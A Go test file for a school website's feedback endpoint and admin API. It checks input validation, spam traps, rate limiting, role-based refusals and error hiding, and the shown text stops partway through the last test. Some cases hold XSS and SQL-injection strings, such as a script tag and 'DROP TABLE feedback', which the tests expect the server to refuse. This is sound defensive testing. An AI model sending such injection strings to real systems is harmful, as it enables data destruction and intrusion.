package handlers

import (
	"bytes"
	"encoding/json"
	"errors"
	"html/template"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"time"

	"school-backend/middleware"
	"school-backend/models"
	"school-backend/services"

	"github.com/DATA-DOG/go-sqlmock"
	"github.com/gorilla/mux"
)

// These tests cover the public visitor feedback endpoint and the admin API that
// manages what it stores.
//
// The public endpoint is the only place on this server where a caller with no
// account can cause a row to be written, so most of what is asserted here is
// about what it REFUSES: a missing message, an oversized one, a rating of 9, a
// category that is not one of the school's, a filled honeypot, a body that is
// not the shape the form sends. A refusal must also be a refusal that never
// reached the database -- asserting the status code alone would pass even if
// the handler had already inserted the row and then decided to answer 400.
//
// The admin endpoints carry the other half: that admin staff, teachers,
// students and parents are turned away from feedback by the handler itself, not
// only by the sidebar not showing them a link.

// errTestDatabaseUnavailable stands in for whatever the driver says when the
// database is unreachable. Its text deliberately names the table and a schema
// object, because that is exactly the kind of detail the public endpoint must
// not pass on to the visitor: if the handler ever leaks the driver's message,
// these words appear in the response and the leak assertion fails.
var errTestDatabaseUnavailable = errors.New(`pq: relation "feedback" does not exist`)

// ---------------------------------------------------------------------------
// Harness
// ---------------------------------------------------------------------------

// newFeedbackTestHandler returns a handler backed by a mock database, with a
// fresh rate limiter so one test's submissions do not throttle the next.
func newFeedbackTestHandler(t *testing.T) (*FeedbackHandler, sqlmock.Sqlmock) {
	t.Helper()

	db, mock, err := sqlmock.New()
	if err != nil {
		t.Fatalf("could not create the mock database: %v", err)
	}
	t.Cleanup(func() { db.Close() })

	return NewFeedbackHandler(db), mock
}

// feedbackPost builds a JSON POST to /feedback, the shape the page's script
// sends.
func feedbackPost(t *testing.T, body string) *http.Request {
	t.Helper()
	req := httptest.NewRequest(http.MethodPost, "/feedback", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Requested-With", "XMLHttpRequest")
	return req
}

// feedbackFormPost builds a plain form POST, the no-JavaScript path.
func feedbackFormPost(t *testing.T, values url.Values) *http.Request {
	t.Helper()
	req := httptest.NewRequest(http.MethodPost, "/feedback", strings.NewReader(values.Encode()))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	return req
}

// validSubmission is a body that satisfies every rule, so each test can change
// exactly one thing and know that is what caused the result.
func validSubmission() map[string]interface{} {
	return map[string]interface{}{
		"name":     "Test Parent",
		"email":    "parent@example.com",
		"category": "suggestion",
		"rating":   "4",
		"message":  "The new gallery page is much easier to use.",
	}
}

// submissionJSON encodes validSubmission with the named keys replaced. A nil
// value removes the key entirely, which is how the "field is missing" cases are
// written.
func submissionJSON(t *testing.T, overrides map[string]interface{}) string {
	t.Helper()
	payload := validSubmission()
	for key, value := range overrides {
		if value == nil {
			delete(payload, key)
			continue
		}
		payload[key] = value
	}
	encoded, err := json.Marshal(payload)
	if err != nil {
		t.Fatalf("could not encode the test submission: %v", err)
	}
	return string(encoded)
}

// expectNoFeedbackQueries asserts a request never touched the database.
//
// This is the assertion that makes the refusals meaningful. A handler that
// inserted the row and then returned 400 would satisfy a status-code check
// while doing exactly the thing the check exists to prevent.
func expectNoFeedbackQueries(t *testing.T, mock sqlmock.Sqlmock) {
	t.Helper()
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("the request queried the database when it should have been refused first: %v", err)
	}
}

// feedbackError extracts the message from a JSON error response, so a test can
// assert WHICH refusal it got rather than only that something was refused. A
// bare 400 assertion passes for the wrong reason -- for instance when the body
// failed to decode at all and the check under test never ran.
func feedbackError(t *testing.T, rec *httptest.ResponseRecorder) string {
	t.Helper()
	var body struct {
		Error string `json:"error"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &body); err != nil {
		t.Fatalf("the response was not a JSON error: %v (%s)", err, rec.Body.String())
	}
	return body.Error
}

// feedbackInsertPattern matches the INSERT that services.Create issues. It is
// spelled out here rather than derived from the service so that a change to the
// statement fails this test instead of silently agreeing with itself.
const feedbackInsertPattern = "INSERT INTO feedback (name, email, category, rating, message)"

// expectInsert queues the INSERT that Create issues, returning the new row's id.
func expectInsert(mock sqlmock.Sqlmock, id int) {
	mock.ExpectQuery(regexp.QuoteMeta(feedbackInsertPattern)).
		WillReturnRows(sqlmock.NewRows([]string{"id"}).AddRow(id))
}

// feedbackColumnsForTest is the column list services.feedbackColumns holds. It
// is repeated here rather than exported from the service so that changing the
// service's list fails these tests instead of silently agreeing with itself.
const feedbackColumnsForTest = "id, name, email, category, rating, message, status, admin_notes, reviewed_at, reviewed_by, created_at, updated_at"

// feedbackRowColumns is the column list every read of the table uses, in the
// order services.scanFeedbackRow expects.
func feedbackRowColumns() *sqlmock.Rows {
	return sqlmock.NewRows([]string{
		"id", "name", "email", "category", "rating", "message",
		"status", "admin_notes", "reviewed_at", "reviewed_by", "created_at", "updated_at",
	})
}

// ---------------------------------------------------------------------------
// The public endpoint: what it accepts
// ---------------------------------------------------------------------------

// TestFeedbackSubmissionStoresValidInput is the happy path. It also pins the
// values that reach the database: the category is the school's own slug rather
// than the label the visitor saw, and the rating arrives as a number.
func TestFeedbackSubmissionStoresValidInput(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	mock.ExpectQuery(regexp.QuoteMeta(feedbackInsertPattern)).
		WithArgs("Test Parent", "parent@example.com", "suggestion", 4, "The new gallery page is much easier to use.").
		WillReturnRows(sqlmock.NewRows([]string{"id"}).AddRow(12))

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, submissionJSON(t, nil)))

	if rec.Code != http.StatusCreated {
		t.Fatalf("expected 201 for a valid submission, got %d: %s", rec.Code, rec.Body.String())
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("the insert did not run as expected: %v", err)
	}

	// The response must not carry the new row's id. Handing sequential ids out
	// of a public endpoint tells anyone watching how much feedback the school
	// receives.
	var body map[string]interface{}
	if err := json.Unmarshal(rec.Body.Bytes(), &body); err != nil {
		t.Fatalf("the response was not JSON: %v (%s)", err, rec.Body.String())
	}
	if _, present := body["id"]; present {
		t.Errorf("the public response exposed an internal id: %s", rec.Body.String())
	}
	if message, _ := body["message"].(string); !strings.Contains(message, "Thank you") {
		t.Errorf("the confirmation did not thank the visitor: %q", message)
	}
}

// TestFeedbackSubmissionAcceptsAnonymousInput checks that leaving the name and
// email empty writes SQL NULL rather than an empty string.
//
// The distinction is the whole point of those columns being nullable: NULL is
// "chose not to say", and the admin screen renders it as "Anonymous" -- so a
// handler that stored an empty string would make every anonymous submission
// read as a blank cell instead.
func TestFeedbackSubmissionAcceptsAnonymousInput(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	mock.ExpectQuery(regexp.QuoteMeta(feedbackInsertPattern)).
		WithArgs(nil, nil, "general", nil, "Please add the school bus timetable to the website.").
		WillReturnRows(sqlmock.NewRows([]string{"id"}).AddRow(13))

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, submissionJSON(t, map[string]interface{}{
		"name":     "",
		"email":    "",
		"rating":   "",
		"category": "",
		"message":  "Please add the school bus timetable to the website.",
	})))

	if rec.Code != http.StatusCreated {
		t.Fatalf("expected 201 for anonymous feedback, got %d: %s", rec.Code, rec.Body.String())
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("anonymous feedback was not stored as NULL: %v", err)
	}
}

// TestFeedbackSubmissionAcceptsJSONRatingNumber checks the endpoint does not
// force a programmatic client to quote its rating.
func TestFeedbackSubmissionAcceptsJSONRatingNumber(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	mock.ExpectQuery(regexp.QuoteMeta(feedbackInsertPattern)).
		WithArgs(nil, nil, "compliment", 5, "The teachers have been wonderful this term.").
		WillReturnRows(sqlmock.NewRows([]string{"id"}).AddRow(14))

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, `{
		"category": "compliment",
		"rating": 5,
		"message": "The teachers have been wonderful this term."
	}`))

	if rec.Code != http.StatusCreated {
		t.Fatalf("expected a bare JSON number to be accepted, got %d: %s", rec.Code, rec.Body.String())
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("the insert did not run as expected: %v", err)
	}
}

// ---------------------------------------------------------------------------
// The public endpoint: what it refuses
// ---------------------------------------------------------------------------

// TestFeedbackSubmissionRefusesInvalidInput walks the field rules. Each case
// must answer 400 AND leave the database untouched.
func TestFeedbackSubmissionRefusesInvalidInput(t *testing.T) {
	cases := []struct {
		name      string
		overrides map[string]interface{}
		raw       string // used instead of overrides when set
	}{
		{name: "missing message", overrides: map[string]interface{}{"message": nil}},
		{name: "blank message", overrides: map[string]interface{}{"message": "     "}},
		{name: "message below the floor", overrides: map[string]interface{}{"message": "hi"}},
		{
			name:      "message over the ceiling",
			overrides: map[string]interface{}{"message": strings.Repeat("a", services.FeedbackMessageMaxLen+1)},
		},
		{name: "invalid email", overrides: map[string]interface{}{"email": "not-an-address"}},
		{
			// "Parent <parent@example.com>" is a valid RFC 5322 mailbox, and it
			// is still refused: this field is an address to reply to, not a
			// header, and accepting the display-name form would store a value
			// that reads as a name on the admin screen.
			name:      "email with a display name",
			overrides: map[string]interface{}{"email": "Parent <parent@example.com>"},
		},
		{
			name:      "overlong email",
			overrides: map[string]interface{}{"email": strings.Repeat("a", 250) + "@example.com"},
		},
		{
			name:      "overlong name",
			overrides: map[string]interface{}{"name": strings.Repeat("n", services.FeedbackNameMaxLen+1)},
		},
		{name: "rating above the range", overrides: map[string]interface{}{"rating": "9"}},
		{name: "rating of zero", overrides: map[string]interface{}{"rating": "0"}},
		{name: "negative rating", overrides: map[string]interface{}{"rating": "-3"}},
		{name: "rating that is not a number", overrides: map[string]interface{}{"rating": "excellent"}},
		{name: "unknown category", overrides: map[string]interface{}{"category": "billing"}},
		{
			// The category must come from the school's own list, so a value
			// that looks like a label is still refused -- otherwise the admin
			// filters, which select on the slug, would never match the row.
			name:      "category supplied as a label rather than a slug",
			overrides: map[string]interface{}{"category": "Website Issue"},
		},
		{
			// A field the form does not send means the request was not built by
			// this page. Accepting it silently would hide a client drifting out
			// of step with the server -- and admin_notes in particular is a
			// column no public caller has any business naming.
			name: "an unexpected field",
			raw:  `{"message":"Please fix the login page.","admin_notes":"set by a stranger"}`,
		},
		{name: "a body that is not an object", raw: `"just a string"`},
		{name: "a body that is not JSON at all", raw: `<feedback><message>hi</message></feedback>`},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			handler, mock := newFeedbackTestHandler(t)

			body := tc.raw
			if body == "" {
				body = submissionJSON(t, tc.overrides)
			}

			rec := httptest.NewRecorder()
			handler.SubmitFeedback(rec, feedbackPost(t, body))

			if rec.Code != http.StatusBadRequest {
				t.Fatalf("expected 400, got %d: %s", rec.Code, rec.Body.String())
			}
			expectNoFeedbackQueries(t, mock)

			// The refusal must not describe the internals. A driver message or
			// an encoder error names Go types and can describe the schema.
			lowered := strings.ToLower(rec.Body.String())
			for _, leak := range []string{"sql", "pq:", "pgx", "goroutine", "reflect", "school-backend/", "stack"} {
				if strings.Contains(lowered, leak) {
					t.Errorf("the refusal leaked an internal detail (%q): %s", leak, rec.Body.String())
				}
			}
		})
	}
}

// TestFeedbackSubmissionRefusesFilledHoneypot checks the honeypot is refused
// rather than silently accepted.
//
// The usual honeypot technique is to report success and store nothing. That is
// wrong for this field: it is named "website", which is exactly what a browser's
// autofill may offer to populate, and a real visitor whose message was
// accepted-looking but discarded would never know to try again.
func TestFeedbackSubmissionRefusesFilledHoneypot(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, submissionJSON(t, map[string]interface{}{
		"website": "http://buy-cheap-things.example",
	})))

	if rec.Code != http.StatusBadRequest {
		t.Fatalf("expected 400 for a filled honeypot, got %d: %s", rec.Code, rec.Body.String())
	}
	// The honeypot path, not some other refusal that happened to be a 400.
	if message := feedbackError(t, rec); !strings.Contains(message, "could not be processed") {
		t.Errorf("the submission was refused for a different reason: %q", message)
	}
	expectNoFeedbackQueries(t, mock)
}

// TestFeedbackSubmissionRefusesImpossibleSpeed checks the time-trap floor.
//
// The stamp is sent the way the form sends it, as a string: the field carries
// the unix time the server rendered the page. Sending it as a JSON number would
// fail to decode, and the test would pass on the decode error while the trap it
// names never ran -- so the reason is asserted as well as the status.
func TestFeedbackSubmissionRefusesImpossibleSpeed(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, submissionJSON(t, map[string]interface{}{
		"form_started": strconv.FormatInt(time.Now().Unix(), 10),
	})))

	if rec.Code != http.StatusBadRequest {
		t.Fatalf("expected 400 for a submission that arrived instantly, got %d: %s", rec.Code, rec.Body.String())
	}
	if message := feedbackError(t, rec); !strings.Contains(message, "could not be processed") {
		t.Errorf("the submission was refused for a different reason: %q", message)
	}
	expectNoFeedbackQueries(t, mock)
}

// TestFeedbackSubmissionAcceptsASlowVisitor is the other half of the time trap:
// there is deliberately NO upper bound. A visitor who opens the form, goes to a
// meeting and submits an hour later has done nothing wrong, and refusing them
// to catch a bot that waits would trade a real visitor for a hypothetical one.
func TestFeedbackSubmissionAcceptsASlowVisitor(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	expectInsert(mock, 21)

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, submissionJSON(t, map[string]interface{}{
		"form_started": strconv.FormatInt(time.Now().Add(-3*time.Hour).Unix(), 10),
	})))

	if rec.Code != http.StatusCreated {
		t.Fatalf("a form left open for three hours was refused, got %d: %s", rec.Code, rec.Body.String())
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("the insert did not run as expected: %v", err)
	}
}

// TestFeedbackSubmissionRefusesAnOversizedBody checks the body cap.
//
// A message cap in the validator is not enough on its own: by the time the
// validator sees the message, the server has already read and held the body.
// The cap has to be on the reader.
func TestFeedbackSubmissionRefusesAnOversizedBody(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	huge := `{"message":"` + strings.Repeat("a", feedbackMaxBodyBytes+1024) + `"}`
	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, huge))

	if rec.Code == http.StatusCreated {
		t.Fatalf("an oversized body was accepted: %s", rec.Body.String())
	}
	expectNoFeedbackQueries(t, mock)
}

// TestFeedbackSubmissionRedirectsForPlainFormPosts covers the no-JavaScript
// path.
//
// The redirect is what stops a browser refresh from resubmitting: after a POST
// that answers 303, the browser's last request becomes a GET and carries no
// body. Answering with the page directly would leave the POST as the last
// request, and a refresh would file the same feedback twice.
func TestFeedbackSubmissionRedirectsForPlainFormPosts(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	expectInsert(mock, 31)

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackFormPost(t, url.Values{
		"name":     {"Test Parent"},
		"email":    {"parent@example.com"},
		"category": {"complaint"},
		"rating":   {"2"},
		"message":  {"The payment page timed out twice before it went through."},
	}))

	if rec.Code != http.StatusSeeOther {
		t.Fatalf("expected a 303 redirect, got %d: %s", rec.Code, rec.Body.String())
	}
	if location := rec.Header().Get("Location"); location != "/feedback?notice=sent" {
		t.Errorf("expected the visitor to be sent back to the form, got %q", location)
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("the insert did not run as expected: %v", err)
	}
}

// TestFeedbackSubmissionRedirectsWithoutEchoingUserText checks the no-JavaScript
// failure path.
//
// The redirect carries a short fixed code and the server looks the sentence up
// from its own table. Reflecting a validation message would put text derived
// from the visitor's input into a link the server then renders -- which is a
// reflected-content bug whether or not the current template happens to escape
// it.
func TestFeedbackSubmissionRedirectsWithoutEchoingUserText(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackFormPost(t, url.Values{
		// Markup in the email field, so the submission fails validation and the
		// handler has a reason to send the visitor back to the form.
		"email":   {`"><script>alert(1)</script>`},
		"message": {"Please check the email validation on this page."},
	}))

	if rec.Code != http.StatusSeeOther {
		t.Fatalf("expected a 303 redirect, got %d: %s", rec.Code, rec.Body.String())
	}

	location := rec.Header().Get("Location")
	for _, echoed := range []string{"script", "alert", "%3C", "<"} {
		if strings.Contains(location, echoed) {
			t.Errorf("the redirect echoed the visitor's input (%q): %q", echoed, location)
		}
	}

	// Every code the handler can emit must be one the page knows how to render,
	// or the visitor is sent to a form that says nothing about what went wrong.
	code := strings.TrimPrefix(location, "/feedback?notice=")
	if _, known := feedbackNotice[code]; !known {
		t.Errorf("the redirect carried a notice code the page cannot render: %q", code)
	}
	expectNoFeedbackQueries(t, mock)
}

// TestFeedbackSubmissionHidesDatabaseErrors checks that a failed insert is
// reported as a generic problem.
//
// A driver error can carry the statement, the table and the constraint name.
// None of that is the visitor's business, and all of it is useful to someone
// probing the endpoint.
func TestFeedbackSubmissionHidesDatabaseErrors(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	mock.ExpectQuery(regexp.QuoteMeta(feedbackInsertPattern)).
		WillReturnError(errTestDatabaseUnavailable)

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, submissionJSON(t, nil)))

	if rec.Code != http.StatusInternalServerError {
		t.Fatalf("expected 500 when the insert fails, got %d: %s", rec.Code, rec.Body.String())
	}

	body := strings.ToLower(rec.Body.String())
	for _, leak := range []string{"relation", "constraint", "column", "does not exist", "insert feedback", "pq:"} {
		if strings.Contains(body, leak) {
			t.Errorf("the error response leaked %q: %s", leak, rec.Body.String())
		}
	}
}

// ---------------------------------------------------------------------------
// The rate limiter
// ---------------------------------------------------------------------------

// TestFeedbackThrottleLimitsRepeatSubmissions covers the limiter directly, with
// an injected clock so the test does not have to wait.
func TestFeedbackThrottleLimitsRepeatSubmissions(t *testing.T) {
	throttle := newFeedbackThrottle()
	now := time.Unix(1_700_000_000, 0)
	throttle.now = func() time.Time { return now }

	if allowed, _ := throttle.allow("203.0.113.5"); !allowed {
		t.Fatal("the first submission from a client was refused")
	}
	throttle.recordStored("203.0.113.5")

	// Immediately afterwards: refused, because a submission was just stored.
	if allowed, reason := throttle.allow("203.0.113.5"); allowed {
		t.Error("a second submission was allowed inside the minimum interval")
	} else if reason == "" {
		t.Error("the refusal carried no reason for the visitor")
	}

	// Past the interval but under the hourly cap: allowed.
	now = now.Add(feedbackMinSubmitInterval + time.Second)
	if allowed, _ := throttle.allow("203.0.113.5"); !allowed {
		t.Error("a submission after the minimum interval was refused")
	}

	// A different client is unaffected by the first one's history.
	if allowed, _ := throttle.allow("198.51.100.9"); !allowed {
		t.Error("one client's history throttled another client")
	}
}

// TestFeedbackThrottleCapsTheHour checks the attempt cap, and that it is
// measured over a rolling hour rather than forever.
func TestFeedbackThrottleCapsTheHour(t *testing.T) {
	throttle := newFeedbackThrottle()
	now := time.Unix(1_700_000_000, 0)
	throttle.now = func() time.Time { return now }

	for i := 0; i < feedbackMaxSubmissionsPerHour; i++ {
		if allowed, _ := throttle.allow("203.0.113.5"); !allowed {
			t.Fatalf("attempt %d inside the cap was refused", i+1)
		}
		now = now.Add(feedbackMinSubmitInterval + time.Second)
	}

	if allowed, _ := throttle.allow("203.0.113.5"); allowed {
		t.Errorf("attempt %d was allowed past the hourly cap", feedbackMaxSubmissionsPerHour+1)
	}

	// An hour after the first attempt, its slot has expired.
	now = now.Add(time.Hour)
	if allowed, _ := throttle.allow("203.0.113.5"); !allowed {
		t.Error("the hourly cap did not expire with time")
	}
}

// TestFeedbackSubmissionRefusesWhenThrottled checks the endpoint wires the
// limiter in, and that a throttled request does not reach the database.
func TestFeedbackSubmissionRefusesWhenThrottled(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	expectInsert(mock, 41)

	rec := httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, submissionJSON(t, nil)))
	if rec.Code != http.StatusCreated {
		t.Fatalf("the first submission was refused: %d %s", rec.Code, rec.Body.String())
	}

	rec = httptest.NewRecorder()
	handler.SubmitFeedback(rec, feedbackPost(t, submissionJSON(t, nil)))
	if rec.Code != http.StatusTooManyRequests {
		t.Fatalf("expected 429 for an immediate second submission, got %d: %s", rec.Code, rec.Body.String())
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("the throttled request still reached the database: %v", err)
	}
}

// TestClientKeyIgnoresForwardedHeaders pins the decision that the limiter keys
// on the peer address and NOT on X-Forwarded-For.
//
// That header is supplied by the client unless a trusted proxy rewrites it, so
// keying on it would let a spammer bypass the limit entirely by inventing a new
// value on every request. A rate limiter keyed on attacker-controlled input is
// not a rate limiter.
func TestClientKeyIgnoresForwardedHeaders(t *testing.T) {
	req := httptest.NewRequest(http.MethodPost, "/feedback", nil)
	req.RemoteAddr = "203.0.113.7:51234"
	req.Header.Set("X-Forwarded-For", "10.0.0.1")
	req.Header.Set("X-Real-IP", "10.0.0.2")

	if key := clientKey(req); key != "203.0.113.7" {
		t.Errorf("the limiter keyed on %q; it must use the peer address", key)
	}

	// Two requests with different forged headers must share one key, or the
	// limit is trivially bypassed by rotating the header.
	other := httptest.NewRequest(http.MethodPost, "/feedback", nil)
	other.RemoteAddr = "203.0.113.7:60000"
	other.Header.Set("X-Forwarded-For", "10.0.0.99")
	if clientKey(other) != clientKey(req) {
		t.Error("rotating X-Forwarded-For produced a new limiter key")
	}
}

// ---------------------------------------------------------------------------
// The admin API
// ---------------------------------------------------------------------------

// adminCall builds a request carrying an identity, for the admin endpoints.
//
// WithIdentity asserts an identity rather than establishing one; it exists so a
// handler can be exercised through the same context keys the auth middleware
// populates, without standing up a JWT and a session row per case.
func adminCall(t *testing.T, method, target, role, body string) *http.Request {
	t.Helper()
	req := httptest.NewRequest(method, target, strings.NewReader(body))
	if body != "" {
		req.Header.Set("Content-Type", "application/json")
	}
	return middleware.WithIdentity(req, "1", role)
}

// withID attaches the mux path variable a handler reads, without building a
// router.
func withID(r *http.Request, id string) *http.Request {
	return mux.SetURLVars(r, map[string]string{"id": id})
}

// TestAdminFeedbackEndpointsRefuseNonAdminRoles is the central permission
// assertion of the feature.
//
// Admin staff is the case that matters most: that account can reach almost
// every other admin page, and this table holds complaints that may be about the
// staff themselves. It is refused here by the handler, which is the check that
// stays true even if someone later wires the route without its guard -- hiding
// the sidebar link is not what protects this.
func TestAdminFeedbackEndpointsRefuseNonAdminRoles(t *testing.T) {
	endpoints := []struct {
		name   string
		method string
		target string
		body   string
		call   func(*FeedbackHandler, http.ResponseWriter, *http.Request)
	}{
		{"detail", http.MethodGet, "/admin/feedback/1", "", (*FeedbackHandler).AdminFeedbackDetail},
		{"status", http.MethodPut, "/admin/feedback/1/status", `{"status":"reviewed"}`, (*FeedbackHandler).AdminFeedbackSetStatus},
		{"notes", http.MethodPut, "/admin/feedback/1/notes", `{"admin_notes":"internal"}`, (*FeedbackHandler).AdminFeedbackSetNotes},
	}

	for _, role := range []string{"staff", "admin_staff", "teacher", "student", "parent", "no-role"} {
		for _, endpoint := range endpoints {
			t.Run(role+"/"+endpoint.name, func(t *testing.T) {
				handler, mock := newFeedbackTestHandler(t)

				req := withID(adminCall(t, endpoint.method, endpoint.target, role, endpoint.body), "1")

				rec := httptest.NewRecorder()
				endpoint.call(handler, rec, req)

				if rec.Code != http.StatusForbidden {
					t.Fatalf("expected 403, got %d: %s", rec.Code, rec.Body.String())
				}
				// The refusal must happen before any query. A handler that read
				// the row and then answered 403 would still have disclosed
				// whether the row exists -- by timing, and by which error came
				// back.
				expectNoFeedbackQueries(t, mock)

				// And it must not describe the system on the way out.
				if body := strings.ToLower(rec.Body.String()); strings.Contains(body, "sql") || strings.Contains(body, "panic") {
					t.Errorf("the refusal leaked an internal detail: %s", rec.Body.String())
				}
			})
		}
	}
}

// TestAdminFeedbackDetailReturnsTheSubmission covers the read path.
func TestAdminFeedbackDetailReturnsTheSubmission(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	rows := feedbackRowColumns().AddRow(
		7, "Test Parent", "parent@example.com", "website_issue", 3,
		"The gallery page will not load on my phone.",
		"new", nil, nil, nil,
		time.Date(2026, 3, 4, 9, 30, 0, 0, time.UTC),
		time.Date(2026, 3, 4, 9, 30, 0, 0, time.UTC),
	)
	mock.ExpectQuery(regexp.QuoteMeta("SELECT " + feedbackColumnsForTest + " FROM feedback WHERE id = $1")).
		WithArgs(7).
		WillReturnRows(rows)

	req := withID(adminCall(t, http.MethodGet, "/admin/feedback/7", "admin", ""), "7")

	rec := httptest.NewRecorder()
	handler.AdminFeedbackDetail(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("expected 200, got %d: %s", rec.Code, rec.Body.String())
	}

	var body map[string]interface{}
	if err := json.Unmarshal(rec.Body.Bytes(), &body); err != nil {
		t.Fatalf("the response was not JSON: %v", err)
	}
	if body["category_label"] != "Website Issue" {
		t.Errorf("the category was not resolved to its label: %v", body["category_label"])
	}
	if body["message"] != "The gallery page will not load on my phone." {
		t.Errorf("the message did not survive the round trip: %v", body["message"])
	}
	if body["rating"] != float64(3) {
		t.Errorf("expected the rating to be reported, got %v", body["rating"])
	}
	if body["status_label"] != "New" {
		t.Errorf("the status was not resolved to its label: %v", body["status_label"])
	}
	if body["reviewed_at"] != "" {
		t.Errorf("an unreviewed row reported a review time: %v", body["reviewed_at"])
	}
}

// TestAdminFeedbackDetailRejectsBadIds checks the path variable is parsed rather
// than passed to the driver.
func TestAdminFeedbackDetailRejectsBadIds(t *testing.T) {
	for _, id := range []string{"abc", "0", "-4", "1 OR 1=1", "1; DROP TABLE feedback"} {
		t.Run(id, func(t *testing.T) {
			handler, mock := newFeedbackTestHandler(t)

			req := withID(adminCall(t, http.MethodGet, "/admin/feedback/x", "admin", ""), id)

			rec := httptest.NewRecorder()
			handler.AdminFeedbackDetail(rec, req)

			if rec.Code != http.StatusBadRequest {
				t.Fatalf("expected 400 for id %q, got %d: %s", id, rec.Code, rec.Body.String())
			}
			expectNoFeedbackQueries(t, mock)
		})
	}
}

// TestAdminFeedbackStatusUpdateWritesTheReviewAudit checks the status change
// records who made it and when.
//
// The reviewer is taken from the session, not from the request body: this is
// the column that answers "who decided this", and an audit trail a caller can
// write someone else's name into is not an audit trail.
func TestAdminFeedbackStatusUpdateWritesTheReviewAudit(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	mock.ExpectExec(regexp.QuoteMeta("UPDATE feedback")).
		WithArgs("reviewed", "admin", 7).
		WillReturnResult(sqlmock.NewResult(0, 1))

	req := withID(adminCall(t, http.MethodPut, "/admin/feedback/7/status", "admin", `{"status":"reviewed"}`), "7")

	rec := httptest.NewRecorder()
	handler.AdminFeedbackSetStatus(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("expected 200, got %d: %s", rec.Code, rec.Body.String())
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("the review audit was not written as expected: %v", err)
	}
}

// TestAdminFeedbackStatusUpdateRefusesAnInventedStatus checks the status is
// validated rather than trusted.
//
// The value arrives from a browser. Without this check the request could write
// any string into the column, including one no filter can select -- and the row
// would then be invisible to every filter while still counting in the totals.
func TestAdminFeedbackStatusUpdateRefusesAnInventedStatus(t *testing.T) {
	for _, status := range []string{"deleted", "DONE", "", "new' OR '1'='1", "resolved; DROP TABLE feedback"} {
		t.Run(status, func(t *testing.T) {
			handler, mock := newFeedbackTestHandler(t)

			payload, err := json.Marshal(map[string]string{"status": status})
			if err != nil {
				t.Fatalf("could not encode the payload: %v", err)
			}
			req := withID(adminCall(t, http.MethodPut, "/admin/feedback/7/status", "admin", string(payload)), "7")

			rec := httptest.NewRecorder()
			handler.AdminFeedbackSetStatus(rec, req)

			if rec.Code != http.StatusBadRequest {
				t.Fatalf("expected 400 for status %q, got %d: %s", status, rec.Code, rec.Body.String())
			}
			expectNoFeedbackQueries(t, mock)
		})
	}
}

// TestAdminFeedbackStatusUpdateClearsTheReviewOnNew checks that moving a row
// back to 'new' clears the review audit.
//
// A row whose status says "not yet reviewed" must not also carry a review
// timestamp: the admin screen prints both side by side, and a pair that
// contradicts itself is worse than losing the earlier timestamp.
func TestAdminFeedbackStatusUpdateClearsTheReviewOnNew(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	mock.ExpectExec(regexp.QuoteMeta("SET status = $1, reviewed_at = NULL, reviewed_by = NULL")).
		WithArgs("new", 7).
		WillReturnResult(sqlmock.NewResult(0, 1))

	req := withID(adminCall(t, http.MethodPut, "/admin/feedback/7/status", "admin", `{"status":"new"}`), "7")

	rec := httptest.NewRecorder()
	handler.AdminFeedbackSetStatus(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("expected 200, got %d: %s", rec.Code, rec.Body.String())
	}
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Errorf("the review audit was not cleared: %v", err)
	}
}

// TestAdminFeedbackNotesUpdate checks the internal note is written.
func TestAdminFeedbackNotesUpdate(t *testing.T) {
	handler, mock := newFeedbackTestHandler(t)

	mock.ExpectExec(regexp.QuoteMeta("UPDATE feedback SET admin_notes = $1")).
		WithArgs("Reported to the ICT teacher; the gallery was fixed on Monday.", 7).
		WillReturnResult(sqlmock.NewResult(0, 1))

	payload, err := json.Marshal(map[string]string{
		"admin_notes": "Reported to the ICT teacher; the gallery was fixed on Monday.",
	})
	if err != nil {
		t.Fatalf("could not encode the payload: %v", err)
	}
	req := withID(adminCall(t, http.MethodPut, "/admin/feedback/7/notes", "admin", string(payload)), "7")

	rec := httptest.NewRecorder()
	handler.AdminFeedbackSetNotes(rec, req)

